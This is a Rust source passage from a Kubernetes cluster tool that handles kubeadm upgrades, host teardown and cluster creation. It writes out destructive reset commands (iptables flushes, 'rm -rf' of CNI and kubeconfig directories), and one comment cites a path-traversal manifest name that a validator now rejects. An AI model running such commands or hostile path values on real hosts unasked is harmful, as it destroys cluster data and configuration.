/// defines) among every host EXCEPT the control-plane leader
/// (`hosts[0]`), which `cluster upgrade` without `--node` already owns —
/// `kubeadm upgrade node` is the wrong verb there (kubeadm's own upgrade
/// procedure runs `upgrade apply` on the leader and `upgrade node`
/// everywhere else), so matching it here would silently run the wrong
/// command against the right host.
fn find_upgrade_target<'a>(spec: &'a ClusterSpec, label: &str) -> Result<&'a HostSpec> {
    let leader = spec.control_plane.hosts.first();
    if leader.is_some_and(|h| h.label() == label) {
        return Err(Error::Invalid(super::po::tf(
            "'{label}' is the control-plane leader — omit --node to upgrade it \
             (that host runs `kubeadm upgrade apply`, not `kubeadm upgrade node`)",
            &[("label", label)],
        )));
    }
    spec.control_plane
        .hosts
        .iter()
        .skip(1)
        .chain(spec.workers.hosts.iter())
        .find(|h| h.label() == label)
        .ok_or_else(|| {
            let names: Vec<String> = spec
                .control_plane
                .hosts
                .iter()
                .skip(1)
                .chain(spec.workers.hosts.iter())
                .map(|h| h.label())
                .collect();
            Error::Invalid(super::po::tf(
                "no host named '{label}' in the manifest — available: {names}",
                &[("label", label), ("names", &names.join(", "))],
            ))
        })
}

/// Bumps `pkg`(s) to `version`, moving the host's `pkgs.k8s.io` repository to
/// that version's MINOR first, and re-holds them afterward.
///
/// The `=<version>-*` apt version glob sidesteps needing the exact Debian
/// revision suffix (`1.32.1-1.1`) that only the repository itself knows —
/// `apt-get install pkg=1.32.1` alone would 404 on the FULL package version
/// string, not the Kubernetes version.
///
/// **BUG FOUND (2026-12-05): no minor upgrade could ever have worked.** This
/// function's own doc-comment used to promise it used «the SAME `pkgs.k8s.io`
/// repository `k8s_recipes::k8s_host_recipes` already configured on this
/// host», and that was precisely the defect. `pkgs.k8s.io` publishes a
/// SEPARATE repository per minor, and Kubernetes documents editing
/// `/etc/apt/sources.list.d/kubernetes.list` as a required step of any minor
/// upgrade («Change the version in the URL to the next available minor
/// release»). Keeping the old repo meant `delonix cluster upgrade --to
/// 1.38.0` on a 1.37 host ran `apt-get install kubeadm=1.38.0-*` against an
/// index that has no 1.38 package at all, and failed on every node. Only
/// PATCH upgrades inside one minor ever worked, and nothing said so.
///
/// The repository step is [`k8s_recipes::k8s_repo_recipe`] — the same recipe
/// `prepare_host` runs — and not an `echo 'deb …'` written here, because two
/// places that configure one repository drift. Its check is version-aware, so
/// a patch upgrade inside the same minor still touches nothing.
fn bump_k8s_packages(target: &SshTarget, label: &str, version: &str, pkgs: &[&str]) -> Result<()> {
    let repo = k8s_recipes::k8s_repo_recipe(version);
    if !remote::ssh_check(target, &repo.check) {
        output::info(&super::po::tf(
            "[{label}] moving the Kubernetes apt repository to v{mm} (a minor upgrade needs it; \
             the packages for {mm} are not in the old minor's index)",
            &[("label", label), ("mm", k8s_recipes::major_minor(version))],
        ));
        remote::ssh_run(target, &repo.apply)
            .map_err(|e| Error::Invalid(format!("[{label}] {}: {e}", repo.name)))?;
    }
    let pkg_specs: Vec<String> = pkgs.iter().map(|p| format!("{p}={version}-*")).collect();
    let unhold = pkgs.join(" ");
    let cmd = format!(
        "apt-mark unhold {unhold} >/dev/null 2>&1; apt-get update -qq && apt-get install -y \
         --allow-change-held-packages {} && apt-mark hold {unhold}",
        pkg_specs.join(" "),
    );
    remote::ssh_run(target, &cmd)
        .map_err(|e| Error::Invalid(format!("[{label}] upgrading {unhold}: {e}")))?;
    Ok(())
}

/// `major.minor.patch` as numbers, from any text that carries it after an
/// optional `v` (`Kubernetes v1.36.8`, `1.37.0`). PURE.
fn parse_k8s_version(text: &str) -> Option<(u32, u32, u32)> {
    let word = text.split_whitespace().last()?;
    let mut parts = word
        .trim_start_matches('v')
        .split(['-', '+'])
        .next()?
        .split('.')
        .map(|p| p.parse::<u32>().ok());
    let v = (parts.next()??, parts.next()??, parts.next()??);
    parts.next().is_none().then_some(v)
}

/// Whether kubeadm can take a node from `from` to `to`: never back, and one
/// minor at a time. Asked BEFORE anything on the node changes — the apt
/// repository used to be moved first, and a jump of three minors or a
/// downgrade was only refused by whatever broke next (#1787). PURE.
fn check_upgrade_step(from: (u32, u32, u32), to: (u32, u32, u32)) -> Result<()> {
    let show = |v: (u32, u32, u32)| format!("{}.{}.{}", v.0, v.1, v.2);
    if to < from {
        return Err(Error::Invalid(super::po::tf(
            "the node runs Kubernetes {from}: {to} is a downgrade, which kubeadm does not support",
            &[("from", &show(from)), ("to", &show(to))],
        )));
    }
    if to.0 != from.0 || to.1 > from.1 + 1 {
        return Err(Error::Invalid(super::po::tf(
            "the node runs Kubernetes {from}: kubeadm upgrades one minor version at a time, so go \
             through {next} before {to}",
            &[
                ("from", &show(from)),
                ("next", &format!("{}.{}", from.0, from.1 + 1)),
                ("to", &show(to)),
            ],
        )));
    }
    Ok(())
}

/// The Kubernetes name of the node behind `target`, asked of the node itself:
/// the kubelet's own credentials say who it is. The manifest cannot answer. It
/// may give only an address, and `kubectl drain <address>` finds no node.
fn kubernetes_node_name(target: &SshTarget, label: &str) -> Result<String> {
    let who = remote::ssh_run_stdout(
        target,
        "kubectl --kubeconfig=/etc/kubernetes/kubelet.conf auth whoami \
         -o jsonpath={.status.userInfo.username}",
    )
    .map_err(|e| Error::Invalid(format!("[{label}] {e}")))?;
    node_name_of_user(&who).map(str::to_string).ok_or_else(|| {
        Error::Invalid(super::po::tf(
            "[{label}] the kubelet identifies itself as '{who}', which is not a node",
            &[("label", label), ("who", who.trim())],
        ))
    })
}

/// `system:node:<name>` → `<name>`, for a name Kubernetes could have given.
/// It becomes an argument of `kubectl`, so nothing else goes through. PURE.
fn node_name_of_user(user: &str) -> Option<&str> {
    let name = user.trim().strip_prefix("system:node:")?;
    let ok = !name.is_empty()
        && !name.starts_with(['-', '.'])
        && name
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '.'));
    ok.then_some(name)
}

/// What an upgrade needs to know, and to refuse, before it touches the node:
/// that `version` is a step kubeadm can take from what the kubelet runs (the
/// last thing an upgrade replaces, so an interrupted one can be repeated), and
/// that the node can be drained. Returns the node's Kubernetes name.
fn upgrade_preflight(
    cluster_name: &str,
    target: &SshTarget,
    label: &str,
    version: &str,
    no_drain: bool,
) -> Result<String> {
    let wanted = parse_k8s_version(version).ok_or_else(|| {
        Error::Invalid(super::po::tf(
            "--to '{v}': name the patch too, as in 1.32.1 — it chooses the packages",
            &[("v", version)],
        ))
    })?;
    let running = remote::ssh_run_stdout(target, "kubelet --version")
        .map_err(|e| Error::Invalid(format!("[{label}] {e}")))?;
    let running = parse_k8s_version(&running).ok_or_else(|| {
        Error::Invalid(super::po::tf(
            "[{label}] could not read the version of its kubelet from '{text}'",
            &[("label", label), ("text", running.trim())],
        ))
    })?;
    check_upgrade_step(running, wanted).map_err(|e| {
        // Same class around it, which prints the prefix once.
        let e = e.to_string();
        let e = e.strip_prefix("invalid argument: ").unwrap_or(&e);
        Error::Invalid(format!("[{label}] {e}"))
    })?;
    let node = kubernetes_node_name(target, label)?;
    if !no_drain {
        // The drain runs from here, after kubeadm has changed the node: find
        // out now that this host has no kubectl or no credentials.
        let kubeconfig = kubeconfig_path_or_hint(cluster_name)?;
        run_kubectl(
            cluster_name,
            &kubeconfig,
            &[
                "get".into(),
                "node".into(),
                node.clone(),
                // Nothing on stdout: this is a question, not the answer.
                "-o".into(),
                "go-template={{\"\"}}".into(),
            ],
        )?;
    }
    Ok(node)
}

/// `--to <version>`, no `--node`: the control-plane LEADER step of kubeadm's
/// own upgrade procedure — bump kubeadm, `kubeadm upgrade apply`, then bump
/// kubelet/kubectl and restart, draining/uncordoning around that last part
/// (the leader still runs workloads unless tainted, so it is drained like
/// any other node touched here).
fn upgrade_control_plane_leader(
    cluster_name: &str,
    spec: &ClusterSpec,
    version: &str,
    no_drain: bool,
) -> Result<()> {
    let leader =
        spec.control_plane.hosts.first().ok_or_else(|| {
            Error::Invalid(super::po::t("manifest has no control-plane host").into())
        })?;
    let target = target_for(leader, &spec.ssh);
    let label = leader.label();

    let node = upgrade_preflight(cluster_name, &target, &label, version, no_drain)?;
    bump_k8s_packages(&target, &label, version, &["kubeadm"])?;
    // No `--cri-socket`: `kubeadm upgrade apply` has no such flag. It reads the
    // socket from what `kubeadm init` recorded on the node.
    remote::ssh_run(&target, &format!("kubeadm upgrade apply v{version} -y"))
        .map_err(|e| Error::Invalid(format!("[{label}] kubeadm upgrade apply: {e}")))?;
    replace_kubelet(cluster_name, &target, &label, &node, version, no_drain)?;
    println!(
        "{}",
        super::po::tf(
            "cluster '{name}': control-plane leader {label} upgraded to {version}",
            &[
                ("name", cluster_name),
                ("label", &label),
                ("version", version)
            ],
        )
    );
    Ok(())
}

/// The half every node shares: drain, new kubelet and kubectl, uncordon.
fn replace_kubelet(
    cluster_name: &str,
    target: &SshTarget,
    label: &str,
    node: &str,
    version: &str,
    no_drain: bool,
) -> Result<()> {
    if !no_drain {
        drain_node(cluster_name, node, true, true, true, None)?;
    }
    bump_k8s_packages(target, label, version, &["kubelet", "kubectl"])?;
    remote::ssh_run(
        target,
        "systemctl daemon-reload && systemctl restart kubelet",
    )
    .map_err(|e| Error::Invalid(format!("[{label}] restarting kubelet: {e}")))?;
    if !no_drain {
        uncordon_node(cluster_name, node)?;
    }
    Ok(())
}

/// `--to <version> <NODE>`: kubeadm's own `upgrade node` step, for
/// every host EXCEPT the leader (other control-planes, and workers).
fn upgrade_one_node(
    cluster_name: &str,
    spec: &ClusterSpec,
    node_label: &str,
    version: &str,
    no_drain: bool,
) -> Result<()> {
    let host = find_upgrade_target(spec, node_label)?;
    let target = target_for(host, &spec.ssh);
    let label = host.label();

    // A kubelet newer than the API server is not a supported cluster, and the
    // leader is who moves the API server.
    if let Some(leader) = spec.control_plane.hosts.first() {
        let running = remote::ssh_run_stdout(
            &target_for(leader, &spec.ssh),
            "sed -n 's/.*kube-apiserver:v\\([0-9.]*\\).*/\\1/p' \
             /etc/kubernetes/manifests/kube-apiserver.yaml",
        )
        .map_err(|e| Error::Invalid(format!("[{}] {e}", leader.label())))?;
        if parse_k8s_version(&running) < parse_k8s_version(version) {
            return Err(Error::Invalid(super::po::tf(
                "the control-plane leader runs Kubernetes {running}: upgrade it to {version} \
                 first, with the same command and no node",
                &[("running", running.trim()), ("version", version)],
            )));
        }
    }
    let node = upgrade_preflight(cluster_name, &target, &label, version, no_drain)?;
    bump_k8s_packages(&target, &label, version, &["kubeadm"])?;
    remote::ssh_run(&target, "kubeadm upgrade node")
        .map_err(|e| Error::Invalid(format!("[{label}] kubeadm upgrade node: {e}")))?;
    replace_kubelet(cluster_name, &target, &label, &node, version, no_drain)?;
    println!(
        "{}",
        super::po::tf(
            "cluster '{name}': node {label} upgraded to {version}",
            &[
                ("name", cluster_name),
                ("label", &label),
                ("version", version)
            ],
        )
    );
    Ok(())
}

/// The per-host teardown Kubernetes documents, as ONE string, so the order is
/// visible and the same on every host.
///
/// `kubeadm reset` is best-effort and explicitly leaves four things behind.
/// The docs name each and give the command: it «does not reset or clean up
/// iptables rules or IPVS tables», it does not clean `/etc/cni/net.d`, it does
/// not clean `$HOME/.kube`, and `/etc/kubernetes/tmp` needs
/// `--cleanup-tmp-dir`. A teardown that ran only `kubeadm reset` would leave a
/// node that fails the NEXT `kubeadm init` at preflight, which is the same
/// class of half-done state this command exists to clear.
///
/// **What it deliberately does not claim.** `iptables -F` reaches nftables on
/// these images (Ubuntu 24.04 ships iptables-nft), but a CNI whose dataplane
/// is eBPF — Cilium — keeps its state in maps no `iptables` flush touches, and
/// `ip link delete` of its devices is not attempted here. The report says so
/// rather than implying the node is pristine; `cluster reset` on a Cilium node
/// is followed by a reboot if the next thing is a different pod network.
///
/// `|| true` on everything after the reset, and ONLY there: a missing
/// `ipvsadm` (not installed unless `kubeProxy: ipvs` was chosen) or an absent
/// `/etc/cni/net.d` must not make a teardown report failure, while
/// `kubeadm reset` itself failing IS the signal that this host did not come
/// clean.
fn reset_host_command() -> String {
    // The things `kubeadm reset` documents that it leaves behind, in the docs'
    // own order. Each tolerates absence: `ipvsadm` is not installed unless
    // `kubeProxy: ipvs` was chosen, and `/etc/cni/net.d` is missing on a host
    // whose CNI never got as far as being written.
    let cleanup = [
        "iptables -F",
        "iptables -t nat -F",
        "iptables -t mangle -F",
        "iptables -X",
        "ipvsadm -C 2>/dev/null",
        "rm -rf /etc/cni/net.d",
        "rm -rf $HOME/.kube",
    ]
    .map(|c| format!("{c} || true"))
    .join("; ");
    // `rc=$?` … `exit $rc`, and NOT one `&&`/`|| true` chain.
    //
    // This shape is the fix for a defect the first version of this function
    // shipped with: `kubeadm reset && iptables -F || true && …` ends in
    // `|| true`, and `&&`/`||` are equal-precedence and left-associative in
    // POSIX sh, so the chain's exit status was the LAST clause's — 0 — even
    // when `kubeadm reset` had failed. `ssh_run` would have returned `Ok`, the
    // host would have been reported clean, and the next `kubeadm init` would
    // have failed at preflight with no explanation on the operator's screen:
    // precisely the silence this phase exists to remove. Capturing `$?` before
    // the cleanups and exiting with it keeps both properties at once — every
    // cleanup still runs, and the reset's verdict is still the command's.
    format!("kubeadm reset -f --cleanup-tmp-dir; rc=$?; {cleanup}; exit $rc")
}

/// The order a teardown has to follow: workers, then the non-leader control
/// planes, then the leader LAST.
///
/// `kubeadm reset` on a host running a STACKED etcd member also removes that
/// member. Resetting the leader first would therefore take the quorum down
/// while members that have not been reset yet still depend on it, and THEIR
/// resets would then block trying to deregister from a cluster that no longer
/// answers. The leader is `control_plane.hosts[0]` — the same host
/// `kubeadm_init` runs `kubeadm init` on, so "leader" means the same thing in
/// both directions of the lifecycle.
///
/// Pure, and separate from [`cmd_reset`], so the order can be asserted without
/// a manifest, an ssh server or a cluster.
fn reset_order(spec: &ClusterSpec) -> Vec<&HostSpec> {
    spec.workers
        .hosts
        .iter()
        .chain(spec.control_plane.hosts.iter().skip(1))
        .chain(spec.control_plane.hosts.first())
        .collect()
}

/// `delonix cluster reset` — the teardown that `mode: ssh` never had.
///
/// **Why it exists.** `kubeadm_init`'s [`ControlPlaneState::Dirty`] names a
/// state the operator then had no command for: `cluster destroy` only handles
/// VM-provisioned clusters (`destroy_vm_cluster`), so a `mode: ssh` cluster
/// whose bootstrap died partway could only be recovered by hand, on every
/// host, from the Kubernetes documentation. For a tool whose first
/// doc-comment promises «idempotent … Idempotency WITHOUT a state file», that
/// was the widest gap in the promise.
///
/// **The order is the etcd quorum's, not the manifest's.** Workers first, then
/// the non-leader control planes, then the leader. `kubeadm reset` on a
/// STACKED control-plane host also removes that host's own etcd member, so
/// resetting the leader first would take the quorum down under the members
/// that have not been reset yet, and their own resets would then hang trying
/// to reach a cluster that no longer answers. Every host is attempted even
/// when one fails — the same choice `apply_ssh`'s parallel host prep makes,
/// and for the same reason: an operator tearing a cluster down wants the list
/// of hosts that did not come clean, not the first one.
fn cmd_reset(file: Option<PathBuf>, node: Option<&str>, force: bool) -> Result<()> {
    let path = manifest::resolve_path(file)?;
    let docs = manifest::load(&path)?;
    let (doc, spec) = single_cluster_doc(&docs)?;
    let name = &doc.metadata.name;
    check_cluster_name(name)?;
    if spec.mode != "ssh" {
        return Err(Error::Invalid(super::po::tf(
            "cluster '{name}': `cluster reset` only applies to `mode: ssh` (hosts this engine \
             does not own) — a `mode: vm` cluster is torn down with `delonix cluster destroy \
             {name}`, which removes the VMs themselves, and a `mode: kind` one the same way",
            &[("name", name)],
        )));
    }
    let ordered = reset_order(&spec);
    let targets: Vec<&HostSpec> = match node {
        Some(n) => {
            let h = ordered
                .iter()
                .copied()
                .find(|h| h.label() == n)
                .ok_or_else(|| {
                    let names: Vec<String> = ordered.iter().map(|h| h.label()).collect();
                    Error::Invalid(super::po::tf(
                        "no host named '{label}' in the manifest — available: {names}",
                        &[("label", n), ("names", &names.join(", "))],
                    ))
                })?;
            vec![h]
        }
        None => ordered,
    };
    let labels: Vec<String> = targets.iter().map(|h| h.label()).collect();
    if !super::prune::confirm(
        force,
        &super::po::tf(
            "`cluster reset` tears down cluster '{name}' on {n} host(s) — pass --force to \
             confirm when not on a terminal",
            &[("name", name), ("n", &targets.len().to_string())],
        ),
        Some(super::po::tf(
            "This runs `kubeadm reset -f` on {hosts} (workers first, control-plane leader \
             last, so the etcd quorum is not taken down under the members still to be \
             reset), then flushes iptables/IPVS and removes /etc/cni/net.d and ~/.kube on \
             each. EVERY Kubernetes workload and all etcd data on those hosts is destroyed. \
             A CNI with an eBPF dataplane (Cilium) keeps state no iptables flush reaches — \
             reboot those hosts before bringing a different pod network up.",
            &[("hosts", &labels.join(", "))],
        )),
        super::po::t("Continue? [y/N]"),
    )? {
        return Ok(());
    }
    let cmd = reset_host_command();
    let mut p = output::Progress::new();
    let mut errors: Vec<String> = Vec::new();
    for h in &targets {
        let label = h.label();
        p.step(
            &format!("{} '{label}'", super::po::t("Resetting host")),
            "🧹",
        );
        match remote::ssh_run(&target_for(h, &spec.ssh), &cmd) {
            Ok(_) => p.ok(),
            Err(e) => {
                // `fail`, not `ok`: a host that was never reached must not be
                // reported with a green tick on a command that destroys data.
                p.fail();
                errors.push(format!("[{label}] kubeadm reset: {e}"));
            }
        }
    }
    // The local side: the cached kubeconfig and the ~/.kube/config entries this
    // cluster was merged into. Left behind, they make `cluster kubectl` talk to
    // an endpoint that no longer has a cluster — the same reason
    // `destroy_vm_cluster` removes them.
    let dest = state_root().join("clusters");
    let _ = remove_ssh_kubeconfig_entries(&dest, name);
    combine_host_prep_errors(errors)?;
    output::info(&super::po::tf(
        "cluster '{name}': {n} host(s) reset — `delonix cluster apply -f {path}` can run again",
        &[
            ("name", name),
            ("n", &targets.len().to_string()),
            ("path", &path.display().to_string()),
        ],
    ));
    Ok(())
}

fn cmd_upgrade(file: Option<PathBuf>, to: &str, node: Option<&str>, no_drain: bool) -> Result<()> {
    if !valid_version(to) {
        return Err(Error::Invalid(super::po::tf(
            "--to '{v}': invalid Kubernetes version (digits and dots only, e.g. 1.32.1)",
            &[("v", to)],
        )));
    }
    let path = manifest::resolve_path(file)?;
    let docs = manifest::load(&path)?;
    let (doc, spec) = single_cluster_doc(&docs)?;
    let name = &doc.metadata.name;
    check_cluster_name(name)?;
    validate(&spec)?;
    if spec.mode != "ssh" {
        return Err(Error::Invalid(super::po::tf(
            "cluster '{name}': `cluster upgrade` only supports `mode: ssh` (already-live hosts) \
             — `mode: kind`/`mode: vm` clusters are recreated, not upgraded in place",
            &[("name", name)],
        )));
    }
    match node {
        None => upgrade_control_plane_leader(name, &spec, to, no_drain),
        Some(n) => upgrade_one_node(name, &spec, n, to, no_drain),
    }
}

/// A cluster name is joined into local paths (`<root>/clusters/<name>/...`,
/// `<name>-kubeconfig.yaml`, the etcd PKI dir) and into remote hostnames, and
/// it comes straight from `metadata.name` of a manifest that may be untrusted.
/// Same whitelist idea as `delonix_vm::valid_vm_name`: `metadata.name:
/// "../../../etc/kubernetes/pki"` used to make `cluster apply` write CA
/// material outside the state root.
pub(crate) fn valid_cluster_name(name: &str) -> bool {
    !name.is_empty()
        && name.len() <= 63
        && !name.starts_with(['-', '.'])
        && !name.contains("..")
        && name
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
}

pub(crate) fn check_cluster_name(name: &str) -> Result<()> {
    if valid_cluster_name(name) {
        Ok(())
    } else {
        Err(Error::Invalid(super::po::tf(
            "invalid cluster name '{name}' — letters, digits, '-', '_' and '.' only, no '..', at most 63 characters",
            &[("name", name)],
        )))
    }
}

pub fn apply(docs: &[ManifestDoc], cri_bin: Option<&std::path::Path>) -> Result<()> {
    for doc in manifest::of_kind(docs, k::CLUSTER) {
        let name = &doc.metadata.name;
        let spec: ClusterSpec = manifest::spec_of(doc)?;
        // The top-level guard only ever looks at the spec's own keys, so a
        // typo INSIDE `spec.network` (`kubeproxy:` for `kubeProxy:`) was
        // swallowed and simply became "the default" — a network setting that
        // reads as honoured and was not, which is the whole class of bug this
        // block exists to stop.
        manifest::warn_unknown_fields_in(doc, "network", CLUSTER_NETWORK_FIELDS);
        validate(&spec)?;
        // `cluster apply` (manifest-driven) keeps the historical timing: no
        // wait for node Ready. `cluster kubeadm --copy-kubeconfig` is the
        // opt-in path for that (see `provision_and_apply`).
        // A manifest has no `--use-context`: `cluster apply -f` is the
        // declarative path and silently repointing `kubectl` is not something a
        // file applied in a loop should do. The printed switch line is how this
        // path says where kubectl ended up.
        apply_one(name, &spec, false, cri_bin, ContextTakeover::Keep)?;
    }
    Ok(())
}

fn apply_one(
    name: &str,
    spec: &ClusterSpec,
    wait_ready: bool,
    cri_bin: Option<&std::path::Path>,
    takeover: ContextTakeover,
) -> Result<()> {
    check_cluster_name(name)?;
    validate(spec)?;
    // `spec.mode` chooses the path — the common fields (k8sVersion/podSubnet/
    // cni) hold in all three; only the mode-specific block changes.
    match spec.mode.as_str() {
        "kind" => return apply_kind(name, spec),
        "vm" => return apply_vm(name, spec, wait_ready, cri_bin, takeover),
        _ => {} // `ssh` follows below (the original path)
    }
    apply_ssh(name, spec, wait_ready, cri_bin, takeover)
}

/// `mode: kind` — nodes in containers on this machine (see `cmd::kindmode`).
/// HA (`spec.controlPlane.count > 1`) is supported: `kindmode::create` provisions
/// an HAProxy container as the `controlPlaneEndpoint` (see `kindmode::create_ha`).
fn apply_kind(name: &str, spec: &ClusterSpec) -> Result<()> {
    let (images, store) = super::util::open_stores()?;
    super::kindmode::create(
        &images,
        &store,
        &super::kindmode::KindCluster {
            retain: false,
            name: name.to_string(),
            image: spec.kind.image.clone(),
            api_port: spec.kind.api_server_port,
            pod_subnet: spec.pod_subnet.clone(),
            service_subnet: spec.service_subnet.clone(),
            cni: spec.cni.clone(),
            k8s_version: spec.k8s_version.clone(),
            workers: spec.workers.count(),
            // The `> 1` case was already rejected above, for the same reason.
            control_planes: 1,
        },
    )
}

/// `cluster apply` of a real kind config (`kind.x-k8s.io/v1alpha4`).
///
/// The same parser and the same `kindmode::create` as `cluster create
/// --config`; only the name resolution differs — a config with no `name:` gets
/// an invented one, matching `cluster create`'s no-`--name` behaviour.
fn apply_kind_config(text: &str, label: &str) -> Result<()> {
    let cfg = super::kindconfig::parse(text, label)?;
    let (images, store) = super::util::open_stores()?;
    let name = match &cfg.name {
        Some(n) => n.clone(),
        None => super::kindmode::random_cluster_name(&store)?,
    };
    super::kindmode::create(
        &images,
        &store,
        &super::kindmode::KindCluster {
            retain: false,
            name,
            image: cfg
                .image
                .clone()
                .unwrap_or_else(|| super::kindmode::DEFAULT_NODE_IMAGE.to_string()),
            api_port: cfg.api_port,
            pod_subnet: cfg.pod_subnet_or_default(),
            service_subnet: cfg.service_subnet_or_default(),
            cni: cfg.cni().to_string(),
            k8s_version: None,
            workers: cfg.workers,
            control_planes: cfg.control_planes,
        },
    )
}

/// The flag defaults of `cluster create`, named so the merge with a
/// `--config` can tell "the user left the flag alone" from "the user set it".
/// They MUST match the `#[arg(default_value…)]` on the `Create` variant.
const CREATE_DEFAULT_POD_SUBNET: &str = "10.244.0.0/16";
const CREATE_DEFAULT_SERVICE_SUBNET: &str = "10.96.0.0/12";
const CREATE_DEFAULT_CNI: &str = "default";

/// The raw `cluster create` flags plus the parsed `--config`, handed to
/// [`build_create_kind_cluster`] to resolve into one [`ResolvedKindCreate`].
struct CreateKindArgs {
    name: Option<String>,
    api_port: Option<u16>,
    workers: u32,
    control_planes: u32,
    image: Option<String>,
    pod_subnet: String,
    service_subnet: String,
    cni: String,
    config: Option<super::kindconfig::KindConfig>,
}

/// A fully-resolved kind-mode cluster request — every field decided, except
/// `name`, which stays `Option` so the caller can invent one when neither the
/// flag nor the config named it.
struct ResolvedKindCreate {
    name: Option<String>,
    image: String,
    api_port: Option<u16>,
    pod_subnet: String,
    service_subnet: String,
    cni: String,
    control_planes: u32,
    workers: u32,
}

/// Resolves the `cluster create` request from the flags and the optional kind
/// `--config`.
///
/// Without `--config` this is the historical flag path. With it, the config is
/// the source of truth for the node topology and the networking, and the
/// node/network flags become mutually exclusive with it — a flag set to a
/// NON-default value alongside `--config` is refused by name rather than
/// silently dropped (the "reports success, does nothing" trap). `--name` and
/// `--image` are the two exceptions: they remain overrides, since a kind config
/// has no CLI-only identity and `kind --name` overrides the config too.
fn build_create_kind_cluster(a: CreateKindArgs) -> Result<ResolvedKindCreate> {
    let Some(cfg) = a.config else {
        return Ok(ResolvedKindCreate {
            name: a.name,
            image: a
                .image
                .unwrap_or_else(|| super::kindmode::DEFAULT_NODE_IMAGE.to_string()),
            api_port: a.api_port,
            pod_subnet: a.pod_subnet,
            service_subnet: a.service_subnet,
            cni: a.cni,
            control_planes: a.control_planes,
            workers: a.workers,
        });
    };

    // Refuse a node/network flag that would fight the config, instead of
    // quietly letting one win. Each entry is (flag name, was-it-set).
    let conflicts: &[(&str, bool)] = &[
        ("--workers", a.workers != 0),
        ("--control-planes", a.control_planes != 1),
        ("--pod-subnet", a.pod_subnet != CREATE_DEFAULT_POD_SUBNET),
        (
            "--service-subnet",
            a.service_subnet != CREATE_DEFAULT_SERVICE_SUBNET,
        ),
        ("--api-port", a.api_port.is_some()),
        ("--cni", a.cni != CREATE_DEFAULT_CNI),
    ];
    if let Some((flag, _)) = conflicts.iter().find(|(_, set)| *set) {
        return Err(Error::coded(
            1707,
            Error::Invalid(super::po::tf(
                "`{flag}` cannot be combined with `--config`: the kind config already decides the \
                 nodes and the networking. Set it in the config file, or drop `--config` and use \
                 the flags",
                &[("flag", flag)],
            )),
        ));
    }

    Ok(ResolvedKindCreate {
        // Flag name wins, then the config's `name:`, then invent one later.
        name: a.name.or(cfg.name.clone()),
        image: a
            .image
            .or_else(|| cfg.image.clone())
            .unwrap_or_else(|| super::kindmode::DEFAULT_NODE_IMAGE.to_string()),
        api_port: cfg.api_port,
        pod_subnet: cfg.pod_subnet_or_default(),
        service_subnet: cfg.service_subnet_or_default(),
        cni: cfg.cni().to_string(),
        control_planes: cfg.control_planes,
        workers: cfg.workers,
    })
}

/// `mode: vm` — provisions VMs from the golden image and bootstraps them over SSH.
/// Reuses `cluster kubeadm`'s `provision_and_apply` (zero duplication).
fn apply_vm(
    name: &str,
    spec: &ClusterSpec,
    wait_ready: bool,
    cri_bin: Option<&std::path::Path>,
    takeover: ContextTakeover,
) -> Result<()> {
    let network = spec.vm.network.clone().ok_or_else(|| {
        Error::Invalid(
            super::po::t(
                "`mode: vm` requires `spec.vm.network` (create it first with `delonix network create`)",
            )
            .into(),
        )
    })?;
    let boot_timeout = spec
        .vm
        .boot_timeout
        .as_deref()
        .map(|t| t.trim_end_matches('s').parse::<u64>().unwrap_or(300))
        .unwrap_or(300);
    provision_and_apply(ProvisionArgs {
        name: name.to_string(),
        node_backend: resolve_node_backend()?,
        control_plane: spec.control_plane.count(),
        workers: spec.workers.count(),
        vm_image: spec.vm.image.clone(),
        network,
        ssh_key: spec.vm.ssh_key.clone(),
        vcpus: spec.vm.vcpus.unwrap_or(2),
        memory: spec.vm.memory.clone().unwrap_or_else(|| "2G".to_string()),
        k8s_version: spec.k8s_version.clone(),
        pod_subnet: spec.pod_subnet.clone(),
        service_subnet: spec.service_subnet.clone(),
        cni: spec.cni.clone(),
        net_block: NetworkBlock {
            dataplane: spec.network.dataplane.clone(),
            kube_proxy: spec.network.kube_proxy.clone(),
            mtu: spec.network.mtu,
            node_mtu: spec.network.node_mtu,
            ip_family: spec.network.ip_family.clone(),
            interface: spec.network.interface.clone(),
            multus: spec.network.multus,
            hubble: spec.network.hubble,
            experimental: spec.network.experimental,
            offline: spec.network.offline,
        },
        boot_timeout,
        copy_kubeconfig: wait_ready,
        // `mode: vm` (manifest-driven) doesn't auto-provision a dedicated etcd
        // cluster this round — only the `cluster kubeadm` CLI's `--etcd-cluster`
        // does (see AGENTS.md). `validate()` rejects `spec.etcd.mode: external`
        // combined with `mode: vm` outright, so this is never silently dropped.
        etcd_cluster: None,
        cri_bin: cri_bin.map(|p| p.to_path_buf()),
        use_context: takeover == ContextTakeover::Switch,
    })
}

/// Combines the per-host `prepare_host` outcomes collected across the
/// parallel `std::thread::scope` in `apply_ssh` into a single `Result` — pure
/// (testable without any real SSH). Empty = every host prepared cleanly.
fn combine_host_prep_errors(errors: Vec<String>) -> Result<()> {
    if errors.is_empty() {
        Ok(())
    } else {
        Err(Error::Invalid(errors.join("; ")))
    }
}

/// `mode: ssh` — remote hosts ALREADY live (the original path, unchanged).
fn apply_ssh(
    name: &str,
    spec: &ClusterSpec,
    wait_ready: bool,
    cri_bin: Option<&std::path::Path>,
    takeover: ContextTakeover,
) -> Result<()> {
    let cri_bin = vmimage::resolve_cri_bin(cri_bin.map(|p| p.to_path_buf()))?;
    let cri_service = vmimage::workspace_dist_file("delonix-cri.service")?;
    // The CLI running THIS command — installed on every node alongside
    // delonix-cri, for the reason `install_cli`'s doc comment states: a node
    // provisioned from a golden image otherwise keeps running whatever
    // `delonix` was baked into it, no matter how new the CRI next to it is.
    let cli_bin = delonix_node::own_exe()
        .and_then(|p| p.canonicalize())
        .map_err(|e| Error::Invalid(format!("resolving this CLI's own binary path: {e}")))?;
    // The node preflight, for a host whose golden predates it. Best-effort on
    // purpose: a `delonix` that cannot produce the script must not refuse to
    // bootstrap a node that already carries one — `run_node_preflight` is
    // where the "neither" case is reported, and it reports it instead of
    // passing in silence.
    let preflight_script = vmimage::workspace_dist_file("delonix-node-preflight.sh").ok();

    // Paired with the role, which the node preflight needs for its port
    // checks. Built from the two lists rather than from a predicate on the
    // host, so «which of these is a control plane» has exactly one answer and
    // it is the manifest's.
    let all_hosts: Vec<(&HostSpec, &'static str)> = spec
        .control_plane
        .hosts
        .iter()
        .map(|h| (h, ROLE_CONTROL_PLANE))
        .chain(spec.workers.hosts.iter().map(|h| (h, ROLE_WORKER)))
        .collect();

